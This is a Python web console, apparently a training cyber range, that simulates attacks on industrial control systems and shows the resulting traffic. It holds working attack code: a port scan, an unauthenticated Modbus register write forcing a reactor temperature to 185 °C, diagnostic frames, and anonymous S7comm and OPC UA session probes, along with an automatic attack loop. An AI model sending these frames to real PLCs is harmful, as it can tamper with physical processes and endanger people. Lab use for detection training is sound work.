#!/usr/bin/env python3
import json
import socket
import struct
import threading
import time
from collections import deque
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PLC_IP = "10.10.10.10"
MY_IP = "10.10.10.99"

STATE_LOCK = threading.Lock()
PACKET_LOG = deque(maxlen=80)
TELEMETRY_HISTORY = deque(maxlen=40)
AUTO_PILOT = False
PKT_SEQ = 0
STATS = {"normal": 0, "threats": 0}


def to_hex_dump(raw: bytes) -> str:
    if not raw:
        return "(sin payload)"
    lines = []
    for i in range(0, len(raw), 16):
        chunk = raw[i:i + 16]
        hex_part = " ".join(f"{b:02X}" for b in chunk)
        asc_part = "".join(chr(b) if 32 <= b <= 126 else "." for b in chunk)
        lines.append(f"{i:04X}: {hex_part:<47}  |{asc_part}|")
    return "\n".join(lines)


def log_packet(src: str, dst: str, port: int, proto: str, fc: str, category: str, mitre: str, summary: str, raw: bytes):
    global PKT_SEQ
    with STATE_LOCK:
        PKT_SEQ += 1
        if category == "NORMAL":
            STATS["normal"] += 1
        elif category != "MITIGACION":
            STATS["threats"] += 1
        PACKET_LOG.appendleft({
            "id": PKT_SEQ,
            "ts": time.strftime("%H:%M:%S"),
            "src": src,
            "dst": dst,
            "port": port,
            "proto": proto,
            "fc": fc,
            "category": category,
            "mitre": mitre,
            "summary": summary,
            "bytes": len(raw),
            "hex": to_hex_dump(raw),
        })


def run_action(action: str) -> dict:
    try:
        if action == "recon":
            puertos = [21, 22, 80, 102, 443, 502, 1880, 4840, 20000, 44818]
            abiertos = []
            for p in puertos:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.25)
                res = s.connect_ex((PLC_IP, p))
                s.close()
                if res == 0:
                    abiertos.append(p)
                time.sleep(0.03)
            log_packet(
                MY_IP, PLC_IP, 0, "TCP-SYN", "SCAN", "RECON", "T0846",
                f"Barrido de puertos OT completado. Servicios abiertos: {abiertos}", b""
            )
            return {"ok": True, "detail": f"Puertos abiertos detectados: {abiertos}"}

        elif action == "tamper":
            frame = struct.pack(">HHHBBHH", 101, 0, 6, 1, 0x06, 1, 185)
            log_packet(
                MY_IP, PLC_IP, 502, "Modbus/TCP", "FC 06", "CRITICO", "T0855 / T0836",
                "Write Single Register -> Reg[1] (Temperatura) = 185 C", frame
            )
            with socket.create_connection((PLC_IP, 502), timeout=2.0) as s:
                s.sendall(frame)
                resp = s.recv(256)
            log_packet(
                PLC_IP, MY_IP, 502, "Modbus/TCP", "FC 06 ACK", "CRITICO", "T0855",
                "PLC confirmo escritura sin autenticacion (185 C activos)", resp
            )
            return {"ok": True, "detail": "Inyeccion Modbus FC 06 (185 C) aceptada por el PLC"}

        elif action == "fc08":
            frame = struct.pack(">HHHBBHH", 102, 0, 6, 1, 0x08, 0, 0)
            log_packet(
                MY_IP, PLC_IP, 502, "Modbus/TCP", "FC 08", "ALTA", "T0816",
                "Diagnostics Sub-function 0x0000 (Return Query Data)", frame
            )
            with socket.create_connection((PLC_IP, 502), timeout=2.0) as s:
                s.sendall(frame)
                resp = s.recv(256)
            log_packet(
                PLC_IP, MY_IP, 502, "Modbus/TCP", "FC 08 ACK", "ALTA", "T0816",
                "PLC respondio a comando diagnostico FC 08", resp
            )
            return {"ok": True, "detail": "Comando diagnostico Modbus FC 08 ejecutado"}

        elif action == "s7opcua":
            cotp_cr = bytes([0x11, 0xE0, 0x00, 0x00, 0x00, 0x01, 0x00, 0xC1, 0x02, 0x01, 0x00, 0xC2, 0x02, 0x01, 0x02, 0xC0, 0x01, 0x0A])
            tpkt = bytes([0x03, 0x00]) + struct.pack(">H", 4 + len(cotp_cr))
            pkt_s7 = tpkt + cotp_cr
            log_packet(
                MY_IP, PLC_IP, 102, "S7comm / COTP", "CR 0xE0", "MEDIA", "T0888",
                "Solicitud conexion ISO-on-TCP sin credenciales hacia CPU S7", pkt_s7
            )
            with socket.create_connection((PLC_IP, 102), timeout=2.0) as s:
                s.sendall(pkt_s7)
                resp_s7 = s.recv(256)
            log_packet(
                PLC_IP, MY_IP, 102, "S7comm / COTP", "CC 0xD0", "MEDIA", "T0888",
                "PLC acepto conexion COTP (Connection Confirm)", resp_s7
            )

            hel_body = struct.pack("<IIIII", 0, 65536, 65536, 16777216, 0) + b"\x00\x00\x00\x00"
            hel_pkt = b"HELF" + struct.pack("<I", 8 + len(hel_body)) + hel_body
            log_packet(
                MY_IP, PLC_IP, 4840, "OPC UA Binary", "HELF", "MEDIA", "T0801",
                "Apertura de sesion OPC UA anonima (SecurityPolicy None)", hel_pkt
            )
            with socket.create_connection((PLC_IP, 4840), timeout=2.0) as s:
                s.sendall(hel_pkt)
                resp_opc = s.recv(256)
            log_packet(
                PLC_IP, MY_IP, 4840, "OPC UA Binary", "ACKF", "MEDIA", "T0801",
                "Servidor OPC UA devolvio Acknowledge sin certificado", resp_opc
            )
            return {"ok": True, "detail": "Sesiones S7comm (102) y OPC UA (4840) enumeradas"}

        elif action == "restore":
            frame_t = struct.pack(">HHHBBHH", 201, 0, 6, 1, 0x06, 1, 75)
            frame_p = struct.pack(">HHHBBHH", 202, 0, 6, 1, 0x06, 2, 24)
            with socket.create_connection((PLC_IP, 502), timeout=2.0) as s:
                s.sendall(frame_t)
                s.recv(256)
                s.sendall(frame_p)
                s.recv(256)
            log_packet(
                MY_IP, PLC_IP, 502, "Modbus/TCP", "FC 06", "MITIGACION", "RECOVERY",
                "Restauracion segura: Temperatura=75 C y Presion=2.4 bar", frame_t
            )
            return {"ok": True, "detail": "Proceso restaurado a parametros seguros (75 C / 2.4 bar)"}

        return {"ok": False, "detail": "Accion desconocida"}
    except Exception as exc:
        return {"ok": False, "detail": str(exc)}


def telemetry_loop():
    tid = 500
    while True:
        try:
            tid = (tid + 1) % 60000
            req = struct.pack(">HHHBBHH", tid, 0, 6, 1, 0x03, 0, 4)
            with socket.create_connection((PLC_IP, 502), timeout=1.5) as s:
                s.sendall(req)
                resp = s.recv(256)
            if len(resp) >= 17:
                nivel, temp, pres, valv = struct.unpack(">HHHH", resp[9:17])
                with STATE_LOCK:
                    TELEMETRY_HISTORY.append({
                        "ts": time.strftime("%H:%M:%S"),
                        "nivel": nivel,
                        "temp": temp,
                        "presion": round(pres / 10.0, 1),
                        "valvula": valv,
                    })
                log_packet(
                    "10.10.10.15", PLC_IP, 502, "Modbus/TCP", "FC 03", "NORMAL", "-",
                    f"Lectura ciclica -> Nivel:{nivel}% | Temp:{temp}C | Pres:{pres/10.0}bar", resp
                )
        except Exception:
            pass
        time.sleep(2.0)


def autopilot_loop():
    secuencia = ["recon", "tamper", "restore", "fc08", "s7opcua"]
    idx = 0
    while True:
        time.sleep(8.0)
        with STATE_LOCK:
            activo = AUTO_PILOT
        if activo:
            accion = secuencia[idx % len(secuencia)]
            idx += 1
            run_action(accion)


HTML_PAGE = """<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<title>OT Cyber Range — Consola Visual Zona 0/1</title>
<style>
  :root {
    --bg: #0b1120; --panel: #111827; --border: #1f2937; --text: #e5e7eb;
    --muted: #9ca3af; --accent: #38bdf8; --ok: #22c55e; --warn: #f59e0b; --danger: #ef4444;
  }
  * { box-sizing: border-box; }
  body { margin: 0; font-family: system-ui, -apple-system, sans-serif; background: var(--bg); color: var(--text); }
  header {
    display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center;
    padding: 14px 22px; background: var(--panel); border-bottom: 1px solid var(--border); gap: 12px;
  }
  header h1 { margin: 0; font-size: 1.15rem; color: var(--accent); }
  .links a {
    color: var(--text); text-decoration: none; background: #1e293b; border: 1px solid #334155;
    padding: 6px 12px; border-radius: 6px; font-size: 0.85rem; margin-left: 6px; display: inline-block;
  }
  .links a:hover { border-color: var(--accent); color: var(--accent); }
  .grid { display: grid; grid-template-columns: 360px 1fr; gap: 16px; padding: 16px 22px; }
  @media (max-width: 980px) { .grid { grid-template-columns: 1fr; } }
  .card { background: var(--panel); border: 1px solid var(--border); border-radius: 10px; padding: 16px; }
  .card h2 { margin: 0 0 12px 0; font-size: 0.95rem; text-transform: uppercase; letter-spacing: 0.04em; color: var(--muted); }
  .btn {
    width: 100%; text-align: left; padding: 11px 14px; margin-bottom: 9px; border-radius: 8px;
    border: 1px solid var(--border); background: #162033; color: var(--text); cursor: pointer;
    font-size: 0.9rem; transition: 0.15s;
  }
  .btn:hover { border-color: var(--accent); transform: translateY(-1px); }
  .btn small { display: block; color: var(--muted); font-size: 0.78rem; margin-top: 2px; }
  .btn.danger { border-left: 4px solid var(--danger); }
  .btn.warn { border-left: 4px solid var(--warn); }
  .btn.info { border-left: 4px solid var(--accent); }
  .btn.ok { border-left: 4px solid var(--ok); }
  .autopilot-box {
    display: flex; align-items: center; justify-content: space-between;
    padding: 10px 12px; background: #0f172a; border: 1px solid #1e293b; border-radius: 8px; margin-bottom: 14px;
  }
  .metrics { display: grid; grid-template-columns: repeat(4, 1fr); gap: 12px; margin-bottom: 14px; }
  @media (max-width: 700px) { .metrics { grid-template-columns: repeat(2, 1fr); } }
  .metric { background: #0f172a; border: 1px solid var(--border); border-radius: 8px; padding: 12px; }
  .metric .label { font-size: 0.78rem; color: var(--muted); }
  .metric .val { font-size: 1.45rem; font-weight: 700; margin-top: 4px; }
  .alert-banner {
    padding: 10px 14px; border-radius: 8px; margin-bottom: 14px; font-weight: 600; font-size: 0.9rem;
    background: rgba(34, 197, 94, 0.12); border: 1px solid rgba(34, 197, 94, 0.35); color: #86efac;
  }
  .alert-banner.crit {
    background: rgba(239, 68, 68, 0.16); border-color: rgba(239, 68, 68, 0.5); color: #fca5a5;
  }
  .chart-wrap { background: #0f172a; border: 1px solid var(--border); border-radius: 8px; padding: 10px; margin-bottom: 14px; }
  .table-wrap { max-height: 290px; overflow-y: auto; border: 1px solid var(--border); border-radius: 8px; }
  table { width: 100%; border-collapse: collapse; font-size: 0.83rem; }
  th, td { padding: 8px 10px; text-align: left; border-bottom: 1px solid var(--border); }
  th { background: #0f172a; position: sticky; top: 0; color: var(--muted); }
  tr:hover { background: #1e293b; cursor: pointer; }
  .badge { padding: 2px 7px; border-radius: 4px; font-size: 0.74rem; font-weight: 700; }
  .b-NORMAL { background: rgba(34,197,94,0.18); color: #86efac; }
  .b-RECON, .b-MEDIA { background: rgba(56,189,248,0.18); color: #7dd3fc; }
  .b-ALTA { background: rgba(245,158,11,0.2); color: #fcd34d; }
  .b-CRITICO { background: rgba(239,68,68,0.24); color: #fca5a5; }
  .b-MITIGACION { background: rgba(168,85,247,0.2); color: #d8b4fe; }
  pre {
    background: #090d16; border: 1px solid var(--border); border-radius: 8px; padding: 12px;
    font-size: 0.8rem; color: #93c5fd; overflow-x: auto; margin: 10px 0 0 0; min-height: 82px;
  }
  .toast { font-size: 0.82rem; color: var(--accent); min-height: 20px; margin-top: 6px; }
</style>
</head>
<body>
<header>
  <h1>ZONA 0/1 OT STUDIO — Simulación de Amenazas y Análisis de Tráfico</h1>
  <div class="links">
    <a href="http://localhost:3000" target="_blank">Wireshark Web (:3000)</a>
    <a href="http://localhost:5636" target="_blank">EveBox IDS (:5636)</a>
    <a href="http://localhost:1881" target="_blank">FUXA SCADA (:1881)</a>
  </div>
</header>

<div class="grid">
  <div>
    <div class="card">
      <h2>Automatización y Escenarios OT</h2>
      <div class="autopilot-box">
        <div>
          <strong>Piloto Automático (Demo)</strong>
          <div style="font-size:0.78rem;color:var(--muted)">Ciclo autónomo cada 8 s</div>
        </div>
        <input type="checkbox" id="autoToggle" style="width:20px;height:20px;cursor:pointer" onchange="toggleAuto(this.checked)" />
      </div>

      <button class="btn info" onclick="triggerAttack('recon')">
        1. Reconocimiento Activo (MITRE T0846)
        <small>Barrido TCP SYN sobre puertos 102, 502, 4840...</small>
      </button>
      <button class="btn danger" onclick="triggerAttack('tamper')">
        2. Inyección Térmica Modbus FC 06 (T0855)
        <small>Escribe 185 °C en Reg[1] sin autenticación</small>
      </button>
      <button class="btn warn" onclick="triggerAttack('fc08')">
        3. Perturbación Diagnóstica FC 08 (T0816)
        <small>Envía subfunción diagnóstica Modbus 0x0000</small>
      </button>
      <button class="btn info" onclick="triggerAttack('s7opcua')">
        4. Enumeración S7comm (102) + OPC UA (4840)
        <small>Sesiones COTP 0xE0 y HELF anónimas</small>
      </button>
      <button class="btn ok" onclick="triggerAttack('restore')">
        5. Restaurar Proceso Seguro (75 °C)
        <small>Devuelve consignas normales al PLC</small>
      </button>
      <div class="toast" id="toastMsg">Listo. Selecciona un escenario o activa el piloto automático.</div>
    </div>
  </div>

  <div>
    <div class="card">
      <h2>Estado Físico del Reactor (10.10.10.10) y Tráfico</h2>
      <div id="statusBanner" class="alert-banner">OPERACIÓN NORMAL — Parámetros físicos dentro de límites seguros</div>

      <div class="metrics">
        <div class="metric"><div class="label">Nivel Tanque</div><div class="val" id="mNivel">-- %</div></div>
        <div class="metric"><div class="label">Temperatura</div><div class="val" id="mTemp">-- °C</div></div>
        <div class="metric"><div class="label">Presión Interna</div><div class="val" id="mPres">-- bar</div></div>
        <div class="metric"><div class="label">Tramas (Normal / Amenaza)</div><div class="val" id="mStats">0 / 0</div></div>
      </div>

      <div class="chart-wrap">
        <div style="font-size:0.78rem;color:var(--muted);margin-bottom:4px">Evolución en tiempo real: Temperatura (°C, línea roja) vs Presión (×10 bar, línea azul)</div>
        <svg id="trendSvg" viewBox="0 0 600 95" width="100%" height="95"></svg>
      </div>

      <h2>Captura Viva de Paquetes (Clic en una fila para inspeccionar Hexadecimal)</h2>
      <div class="table-wrap">
        <table>
          <thead>
            <tr><th>Hora</th><th>Origen → Destino</th><th>Protocolo</th><th>Función</th><th>Estado</th><th>Detalle</th></tr>
          </thead>
          <tbody id="pktBody"></tbody>
        </table>
      </div>
      <pre id="hexBox">Haz clic sobre cualquier trama capturada para inspeccionar su volcado hexadecimal y ASCII...</pre>
    </div>
  </div>
</div>

<script>
let selectedHex = "";

async function triggerAttack(action) {
  document.getElementById("toastMsg").textContent = "Ejecutando escenario: " + action + "...";
  const res = await fetch("/api/attack", {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({action})
  });
  const data = await res.json();
  document.getElementById("toastMsg").textContent = data.detail || "Completado";
  refreshState();
}

async function toggleAuto(enabled) {
  await fetch("/api/autopilot", {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({enabled})
  });
  document.getElementById("toastMsg").textContent = enabled ? "Piloto automático ACTIVADO" : "Piloto automático desactivado";
}

function showHex(hexStr) {
  selectedHex = hexStr;
  document.getElementById("hexBox").textContent = hexStr;
}

function renderChart(hist) {
  const svg = document.getElementById("trendSvg");
  if (!hist || hist.length < 2) { svg.innerHTML = ""; return; }
  const w = 600, h = 95;
  const ptsTemp = hist.map((p, i) => {
    const x = (i / (hist.length - 1)) * w;
    const y = h - Math.min(h - 6, Math.max(6, (p.temp / 210) * h));
    return `${x.toFixed(1)},${y.toFixed(1)}`;
  }).join(" ");
  const ptsPres = hist.map((p, i) => {
    const x = (i / (hist.length - 1)) * w;
    const y = h - Math.min(h - 6, Math.max(6, ((p.presion * 10) / 110) * h));
    return `${x.toFixed(1)},${y.toFixed(1)}`;
  }).join(" ");
  svg.innerHTML = `
    <polyline fill="none" stroke="#38bdf8" stroke-width="2" points="${ptsPres}" />
    <polyline fill="none" stroke="#ef4444" stroke-width="2.2" points="${ptsTemp}" />
  `;
}

async function refreshState() {
  try {
    const res = await fetch("/api/state");
    const data = await res.json();
    document.getElementById("autoToggle").checked = data.auto_pilot;
    document.getElementById("mStats").textContent = `${data.stats.normal} / ${data.stats.threats}`;

    if (data.telemetry.length > 0) {
      const last = data.telemetry[data.telemetry.length - 1];
      document.getElementById("mNivel").textContent = last.nivel + " %";
      document.getElementById("mTemp").textContent = last.temp + " °C";
      document.getElementById("mPres").textContent = last.presion + " bar";
      const banner = document.getElementById("statusBanner");
      if (last.temp >= 120) {
        banner.className = "alert-banner crit";
        banner.textContent = `ALERTA CRÍTICA DE PROCESO — Sobretemperatura (${last.temp} °C) y escalada de presión (${last.presion} bar)`;
      } else {
        banner.className = "alert-banner";
        banner.textContent = "OPERACIÓN NORMAL — Parámetros físicos dentro de límites seguros";
      }
      renderChart(data.telemetry);
    }

    const tbody = document.getElementById("pktBody");
    tbody.innerHTML = data.packets.map(p => `
      <tr onclick='showHex(${JSON.stringify(p.hex)})'>
        <td>${p.ts}</td>
        <td>${p.src} → ${p.dst}:${p.port}</td>
        <td>${p.proto}</td>
        <td><strong>${p.fc}</strong></td>
        <td><span class="badge b-${p.category}">${p.category}</span></td>
        <td>${p.summary}</td>
      </tr>
    `).join("");
  } catch (e) {}
}

setInterval(refreshState, 1500);
refreshState();
</script>
</body>
</html>
"""


class Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass

    def _send_json(self, obj, code=200):
        body = json.dumps(obj).encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if self.path == "/api/state":
            with STATE_LOCK:
                payload = {
                    "auto_pilot": AUTO_PILOT,
                    "stats": dict(STATS),
                    "telemetry": list(TELEMETRY_HISTORY),
                    "packets": list(PACKET_LOG),
                }
            self._send_json(payload)
        else:
            body = HTML_PAGE.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    def do_POST(self):
        global AUTO_PILOT
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length).decode("utf-8") if length else "{}"
        data = json.loads(raw)

        if self.path == "/api/attack":
            res = run_action(data.get("action", ""))
            self._send_json(res)
        elif self.path == "/api/autopilot":
            with STATE_LOCK:
                AUTO_PILOT = bool(data.get("enabled", False))
            self._send_json({"ok": True, "auto_pilot": AUTO_PILOT})
        else:
            self._send_json({"ok": False}, 404)


if __name__ == "__main__":
    threading.Thread(target=telemetry_loop, daemon=True).start()
    threading.Thread(target=autopilot_loop, daemon=True).start()
    print("[OT-STUDIO] Consola visual activa en http://0.0.0.0:8080", flush=True)
    ThreadingHTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
